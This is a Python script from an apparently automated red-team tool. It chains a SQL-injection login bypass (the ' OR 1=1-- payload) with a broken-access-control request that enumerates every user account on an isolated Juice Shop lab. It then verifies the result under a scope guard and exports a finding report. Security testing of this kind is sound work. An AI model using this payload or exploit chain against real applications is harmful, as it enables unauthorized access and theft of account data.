"""M03-03 live multi-step attack chain against the Red-only Docker lab (Juice Shop).

Separately approved lab-attack path. This composes a *two-weakness* exploit chain and runs
it through the unchanged R1 verify-then-promote gate against the live, isolated Juice Shop
container -- an "unseen target" (SRS M03-03, Mandatory):

    Step 1  (CWE-89, SQL injection / authentication bypass)
        POST /rest/user/login with ``' OR 1=1--`` returns a valid session token with no
        credentials. The token is *extracted* -- it is the capability the next step needs.

    Step 2  (CWE-285, broken access control)
        GET /api/Users, carrying the Bearer token step 1 produced, enumerates *every*
        account on the instance. The step cannot run without step 1's output, so the two
        weaknesses interact: one unlocks the other.

The chain is composed by the generic :mod:`red_team.orchestrator.chain_planner` (login +
capability-dataflow link), then verified live: only a candidate that *replays* ``vulnerable``
-- both links firing, the failure assertions not -- is promoted to a Finding (M04-03, the
anti-hallucination gate). The scope guard pins every request to the lab host and port, so
nothing but the lab is reachable. Synthetic data only; never run near production.

Run (from the repo root, stack up)::

    docker compose --env-file .env.example exec -T red python /app/red/lab/chain_attack.py

It writes the verified Finding v1.0 and its SARIF to ``lab/evidence/`` and prints an honest
per-step trace. Nothing is rounded up: if a link does not fire live, there is no finding.
"""

from __future__ import annotations

import json
import os
import sys
import uuid
from pathlib import Path

RED_DIR = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(RED_DIR / "src"))

from red_team.models.asm import Endpoint  # noqa: E402
from red_team.orchestrator.business_logic import LoginSpec, VulnInfo  # noqa: E402
from red_team.orchestrator.chain_planner import (  # noqa: E402
    ChainLink,
    ChainNode,
    ChainPlan,
    LinkStep,
    compose_chain,
)
from red_team.reporting.export_guard import prepare_for_queue  # noqa: E402
from red_team.reporting.finding_builder import build_finding  # noqa: E402
from red_team.reporting.secrets import SecretStore  # noqa: E402
from red_team.scope import (  # noqa: E402
    PinnedHTTPTransport,
    PortRestrictedGuard,
    SystemResolver,
    load_scope_config,
)
from red_team.models.poc import ReplayResult  # noqa: E402
from red_team.verification import promote, replay  # noqa: E402

HOST = "http://juice-shop.lab:3000"
PORT = 3000
# The Juice Shop lab asset and the exercise. Overridable so the finding can be bound to the
# ids GRC actually knows (its seeded juice-shop.lab asset and its active exercise), which
# API-03 requires -- see the integrated round-trip at the bottom.
ASSET_ID = os.environ.get("RED_CHAIN_ASSET_ID", "d8162aaf-6c70-42ed-8e96-7ffa40104d0e")
EXERCISE_RUN_ID = os.environ.get("RED_CHAIN_EXERCISE_ID") or str(uuid.uuid4())
SCOPE = RED_DIR / "config" / "scope.yaml"
# writable override (the container runs unprivileged; lab/ is root-owned)
EVIDENCE = Path(os.environ.get("RED_EVIDENCE_DIR", str(RED_DIR / "lab" / "evidence")))

# ---- the two interacting weaknesses -------------------------------------------------------

# W1 is modelled as the chain's login step: the injection IS the authentication, and it
# grants the ``token`` capability with no real credentials.
SQLI_LOGIN = LoginSpec(
    endpoint=Endpoint.model_validate(
        {"id": "ep-001", "url": f"{HOST}/rest/user/login", "method": "POST", "source": "har"}
    ),
    credentials={"email": "' OR 1=1--", "password": "x"},  # SQLi auth-bypass payload (CWE-89)
    token_path="$.authentication.token",
    session_type="jwt",
)

# W2: broken access control -- the obtained session enumerates every account.
BAC_VULN = VulnInfo(
    category="api_mobile",
    name="Broken access control: the Users API enumerates every account",
    cwe="CWE-285",
    mitre_attack_id="T1087",  # Account Discovery
    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
    cvss_score=6.5,
)

USER_ENUM_LINK = ChainLink(
    name="user_enumeration",
    technique="bac.user_enumeration",
    requires=frozenset({"token"}),  # consumes the capability the SQLi login produced
    grants=frozenset({"all_accounts"}),
    step=LinkStep(
        method="GET",
        url=f"{HOST}/api/Users",
        expected_status=200,
        headers={"Authorization": "Bearer {{cap:token}}"},  # rewritten to {{s1.token}}
        expected_json_path="$.status",
    ),
    vulnerability=BAC_VULN,
    # vulnerable only if the response is a success envelope AND it discloses other accounts
    # (the 11th user's email proves cross-account enumeration, not just "read self")
    success=(
        ("json_path_value", "eq", "success", "$.status"),
        ("json_path_value", "ne", "", "$.data[10].email"),
    ),
    failure=(
        ("status", "eq", 401, None),
        ("status", "eq", 403, None),
    ),
    evidence_type="cross_account",
    evidence_detail="live: an injected session (no credentials) enumerated every lab account",
)


def main() -> int:
    EVIDENCE.mkdir(parents=True, exist_ok=True)
    scope = load_scope_config(SCOPE)
    guard = PortRestrictedGuard(scope, SystemResolver(), allowed_ports={PORT})
    secrets = SecretStore()

    # 1) compose the chain into one end-to-end PoC (login s1 + the W2 link s2)
    composed = compose_chain(
        ChainPlan(links=(USER_ENUM_LINK,), goal="all_accounts"),
        asset_id=ASSET_ID,
        exercise_run_id=EXERCISE_RUN_ID,
        login=SQLI_LOGIN,
        control_url=f"{HOST}/rest/products/search?q=apple",  # benign public 200 control
    )
    poc = composed.candidate

    print("=" * 72)
    print("M03-03 live attack chain  -- target:", HOST, "(unseen, isolated)")
    print("=" * 72)
    for s in poc.steps:
        print(f"  step {s.step_id}: {s.method.value} {s.url}")

    # 2) verify live through the unchanged R1 gate (scope-guarded, pinned transport)
    outcome = replay(
        poc,
        guard=guard,
        transport=PinnedHTTPTransport(guard),
        secrets=secrets,
        exercise_run_id=EXERCISE_RUN_ID,
        live=True,
    )
    print("-" * 72)
    print("replay result :", outcome.result.value)
    print("reason        :", outcome.reason)
    print("control check :", outcome.control_check.value)
    for rec in outcome.steps:
        print(f"  {rec.step_id}: HTTP {rec.status}  expected_met={rec.expected_met}")

    if outcome.result is not ReplayResult.VULNERABLE:
        print("\nNOT VERIFIED -- no finding produced (anti-hallucination gate held).")
        return 1

    # 3) promote the verified replay and build the chain Finding (both weaknesses as nodes)
    verified = promote(poc, outcome)
    chain_nodes = [
        ChainNode(poc_step_id="s1", order=1, technique="sqli.auth_bypass"),
        ChainNode(poc_step_id="s2", order=2, technique="bac.user_enumeration"),
    ]
    finding = build_finding(verified, chain=chain_nodes)

    # 4) run the export guard (secret scan) and write the evidence
    payload = prepare_for_queue(finding, secrets)
    (EVIDENCE / "chain_finding.json").write_bytes(payload)
    (EVIDENCE / "chain_finding.sarif").write_text(
        json.dumps(finding.sarif.model_dump(mode="json"), indent=2), encoding="utf-8"
    )

    print("-" * 72)
    print("VERIFIED CHAIN FINDING")
    print("  finding_id :", finding.finding_id)
    print("  title      :", finding.title)
    print("  cwe/cvss   :", finding.cwe, finding.cvss_score, finding.cvss_vector)
    print("  mitre      :", finding.mitre_attack_id)
    print("  chain_steps:")
    for cs in finding.chain_steps:
        print(f"    {cs.order}. [{cs.poc_step_id}] {cs.description}  mitre={cs.mitre_attack_id}")
    print("  evidence   :", finding.evidence.type, "--", finding.evidence.detail)
    print("  bytes      :", len(payload), "(export guard passed)")
    print("\nwrote:", EVIDENCE / "chain_finding.json")
    print("wrote:", EVIDENCE / "chain_finding.sarif")

    # 5) optional integrated round-trip: submit the verified finding to GRC (API-03) and read
    # it back (API-03R). Set GRC_SUBMIT_URL (e.g. http://grc:8000) and GRC_SUBMIT_TOKEN.
    submit_url = os.environ.get("GRC_SUBMIT_URL")
    if submit_url:
        import httpx

        headers = {
            "X-Service-Token": os.environ.get("GRC_SUBMIT_TOKEN", ""),
            "Content-Type": "application/json",
        }
        base = submit_url.rstrip("/")
        print("-" * 72)
        post = httpx.post(f"{base}/api/v1/findings", content=payload, headers=headers, timeout=15)
        print("POST /api/v1/findings (API-03) ->", post.status_code)
        print("  response:", post.text[:300])
        if post.status_code == 201:
            got = httpx.get(
                f"{base}/api/v1/findings/{finding.finding_id}", headers=headers, timeout=15
            )
            print("GET  /api/v1/findings/{id} (API-03R) ->", got.status_code)
            body = got.json()
            print("  stored verified:", body.get("verified"), "| cwe:", body.get("cwe"))
            print("  chain_steps:", len(body.get("chain_steps", [])), "| has sarif:", "sarif" in body)
            return 0 if got.status_code == 200 else 2
        return 2
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
